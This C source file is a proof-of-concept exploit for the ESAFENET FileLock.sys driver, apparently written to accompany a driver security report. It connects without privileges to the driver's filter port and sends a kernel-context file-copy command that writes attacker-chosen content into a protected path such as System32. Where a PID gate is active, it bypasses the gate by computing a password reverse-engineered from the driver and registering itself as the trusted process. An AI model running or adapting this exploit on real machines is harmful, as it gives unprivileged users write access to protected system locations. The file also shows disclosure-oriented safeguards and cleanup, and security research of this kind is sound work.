/*
 * FileLock.sys (ESAFENET, V1.0.240) - PoC for F1 + F4 in driver-security-report.md
 *   Standard user -> \eFileLockPort (NULL DACL) -> cmd 0x3a kernel-context file copy
 *   (ZwCreateFile from kernel mode, OBJ_FORCE_ACCESS_CHECK absent) into a protected path.
 *   If the PID gate is active, cmd 0x0a (StartRelate) is used with the PID-derived
 *   "password" to register this process as the trusted PID, then cmd 0x0b clears it.
 *
 * Build (Linux host, MinGW-w64):
 *   x86_64-w64-mingw32-gcc -O2 -Wall -municode -o filelock_copy_poc.exe filelock_copy_poc.c -lfltlib
 *
 * Usage (on a lab VM with FileLock.sys loaded, as a standard user):
 *   filelock_copy_poc.exe [--selftest] [target_path]
 *   default target: C:\Windows\System32\filelock_poc.txt
 *
 * Effects / cleanup:
 *   - Creates %TEMP%\filelock_poc_src.txt and the target file (target is NOT overwritten
 *     if it already exists; the PoC refuses). Remove the target as administrator afterwards.
 *   - If the gate was active, the vendor service's registered PID is replaced and then
 *     cleared (gate left open). Restart the vendor service or reboot to restore it.
 *   - Sends no kill, delete or rename commands.
 */
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <fltuser.h>
#include <stdio.h>
#include <stdint.h>
#include <string.h>
#include <wchar.h>

#define PORT_NAME       L"\\eFileLockPort"
#define CMD_START_REL   0x0a
#define CMD_STOP_REL    0x0b
#define CMD_COPY_FILE   0x3a
#define PATH_CCH        0x400                 /* wchar[0x400] per path field */
#define NT_INVALID_PARAM 0xC000000Du

#pragma pack(push, 1)
typedef struct {                              /* layout recovered from case 0x3ed1e0 */
    int32_t  cmd;                             /* +0x000 */
    int32_t  pad;                             /* +0x004 */
    wchar_t  src[PATH_CCH];                   /* +0x008 */
    wchar_t  dst[PATH_CCH];                   /* +0x808 */
    uint32_t delete_src;                      /* +0x1008 must stay 0 */
} FL_COPY_MSG;                                /* 0x100c */
typedef struct {                              /* case 0x3ec1a3 */
    int32_t  cmd;
    int32_t  pad;
    uint32_t pid;                             /* +0x8 */
    uint32_t password;                        /* +0xc */
} FL_RELATE_MSG;
#pragma pack(pop)

_Static_assert(sizeof(FL_COPY_MSG) == 0x100c, "copy msg layout");
_Static_assert(sizeof(FL_RELATE_MSG) == 0x10, "relate msg layout");

/* StartRelate password, transcribed from fcn.0003d720 (0x3d773..0x3d8c6). */
static uint32_t relate_password(uint32_t pid)
{
    uint32_t r13 = pid, ebp = 0x450e, esi, ebx, edi, r12, ecx, r8, eax;
    int32_t edx;
    esi = ((r13 + 0x450e) ^ 0xfffff6fdu) | 0x56b4;
    esi += 0x1221;
    ebx = r13 & ebp;
    edi = 0x122u << (r13 & 31);
    r12 = 0x123u - ((((esi - 0x50) & 0x202) | 0xe90f4));
    ebx = (ebx ^ r12) | 0x13bb;
    ebp -= ebx;
    ecx = ebp - r13;
    r8  = ebp * 18;
    edx = (int32_t)(((int64_t)(int32_t)r8 * 0x2aaaaaabLL) >> 32);
    edx >>= 2;
    edx += (int32_t)((uint32_t)edx >> 31);
    r8 -= (uint32_t)edx * 24;
    eax = (ebp + r13 + 0xb9) & 0x122;
    r8  = ((r8 & 0x110) ^ eax) & esi;
    r8 ^= ebp + 0x119;
    r8 |= (ecx + 0x122) & (ebp - 0x1165);
    r8 |= (ebp + 0x1055) & edi & r12;
    return r8;
}

/* Vectors produced by r2 ESIL emulation of the driver's own instructions. */
static int selftest(void)
{
    static const uint32_t v[][2] = {
        {4, 0xed26c}, {1234, 0xecfea}, {5678, 0xefe6e}, {99999, 0xecfee}, {31337, 0xf9a68}};
    for (size_t i = 0; i < sizeof v / sizeof v[0]; i++)
        if (relate_password(v[i][0]) != v[i][1]) {
            wprintf(L"[-] password self-test failed for pid %u\n", v[i][0]);
            return 0;
        }
    return 1;
}

static int is_nt_status(HRESULT hr, uint32_t st)
{   /* FilterSendMessage returns HRESULT_FROM_NT(status) = status | 0x10000000 */
    return ((uint32_t)hr & ~0x10000000u) == (st & ~0x10000000u);
}

static HRESULT send_msg(HANDLE port, void *msg, DWORD len)
{
    DWORD ret = 0;
    return FilterSendMessage(port, msg, len, NULL, 0, &ret);
}

static int to_nt_path(const wchar_t *win, wchar_t *out, size_t cch)
{
    wchar_t full[MAX_PATH];
    DWORD n = GetFullPathNameW(win, MAX_PATH, full, NULL);
    if (n == 0 || n >= MAX_PATH) return 0;
    return _snwprintf(out, cch, L"\\??\\%ls", full) > 0 && wcslen(out) < cch - 1;
}

int wmain(int argc, wchar_t **argv)
{
    const wchar_t *target = L"C:\\Windows\\System32\\filelock_poc.txt";
    wchar_t src[MAX_PATH], tmp[MAX_PATH];
    char marker[128], readback[128] = {0};
    HANDLE port = NULL, h;
    DWORD n;
    HRESULT hr;
    int gate_taken = 0, rc = 1;

    if (!selftest()) return 1;
    if (argc > 1 && wcscmp(argv[1], L"--selftest") == 0) { wprintf(L"[+] self-test ok\n"); return 0; }
    if (argc > 1) target = argv[1];

    if (GetFileAttributesW(target) != INVALID_FILE_ATTRIBUTES) {
        wprintf(L"[-] %ls already exists; refusing to overwrite\n", target);
        return 1;
    }
    /* Show the boundary: this user cannot create the target directly. */
    h = CreateFileW(target, GENERIC_WRITE, 0, NULL, CREATE_NEW, FILE_ATTRIBUTE_NORMAL, NULL);
    if (h != INVALID_HANDLE_VALUE) {
        CloseHandle(h); DeleteFileW(target);
        wprintf(L"[!] current user can already write %ls; run as a standard user for a meaningful test\n", target);
        return 1;
    }
    wprintf(L"[*] direct CreateFile on target denied (error %lu), as expected\n", GetLastError());

    if (!GetTempPathW(MAX_PATH, tmp) || _snwprintf(src, MAX_PATH, L"%lsfilelock_poc_src.txt", tmp) < 0) return 1;
    n = (DWORD)snprintf(marker, sizeof marker, "FileLock.sys cmd 0x3a PoC, written for pid %lu\r\n", GetCurrentProcessId());
    h = CreateFileW(src, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (h == INVALID_HANDLE_VALUE || !WriteFile(h, marker, n, &n, NULL)) { wprintf(L"[-] cannot create %ls\n", src); return 1; }
    CloseHandle(h);

    hr = FilterConnectCommunicationPort(PORT_NAME, 0, NULL, 0, NULL, &port);
    if (FAILED(hr)) { wprintf(L"[-] FilterConnectCommunicationPort failed: 0x%08lx (driver loaded?)\n", (unsigned long)hr); return 1; }
    wprintf(L"[+] connected to %ls without privileges\n", PORT_NAME);

    FL_COPY_MSG *cm = (FL_COPY_MSG *)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, sizeof *cm);
    if (!cm) goto out;
    cm->cmd = CMD_COPY_FILE;
    cm->delete_src = 0;
    if (!to_nt_path(src, cm->src, PATH_CCH) || !to_nt_path(target, cm->dst, PATH_CCH)) { wprintf(L"[-] bad path\n"); goto out; }
    wprintf(L"[*] cmd 0x3a  src=%ls\n                dst=%ls\n", cm->src, cm->dst);

    hr = send_msg(port, cm, sizeof *cm);
    if (is_nt_status(hr, NT_INVALID_PARAM)) {
        /* Gate active (g_RelateProcessPid set by the vendor service): take it over. */
        FL_RELATE_MSG rm = { CMD_START_REL, 0, GetCurrentProcessId(), 0 };
        rm.password = relate_password(rm.pid);
        wprintf(L"[*] PID gate active; cmd 0x0a pid=%u password=0x%x\n", rm.pid, rm.password);
        hr = send_msg(port, &rm, sizeof rm);
        if (FAILED(hr)) { wprintf(L"[-] StartRelate failed: 0x%08lx\n", (unsigned long)hr); goto out; }
        gate_taken = 1;
        hr = send_msg(port, cm, sizeof *cm);
    }
    wprintf(L"[*] cmd 0x3a returned 0x%08lx\n", (unsigned long)hr);

    h = CreateFileW(target, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
    if (h != INVALID_HANDLE_VALUE) {
        ReadFile(h, readback, sizeof readback - 1, &n, NULL);
        CloseHandle(h);
        if (strcmp(readback, marker) == 0) {
            wprintf(L"[+] SUCCESS: %ls created by the driver with attacker content\n", target);
            rc = 0;
        } else wprintf(L"[-] target exists but content differs\n");
    } else wprintf(L"[-] target not readable/created (error %lu)\n", GetLastError());

out:
    if (gate_taken) {
        FL_RELATE_MSG sm = { CMD_STOP_REL, 0, 0, 0 };
        send_msg(port, &sm, sizeof sm);
        wprintf(L"[*] cmd 0x0b sent; gate cleared. Restart the vendor service to re-register it.\n");
    }
    if (cm) HeapFree(GetProcessHeap(), 0, cm);
    if (port) CloseHandle(port);
    DeleteFileW(src);
    if (rc == 0) wprintf(L"[*] cleanup: delete %ls as administrator\n", target);
    return rc;
}
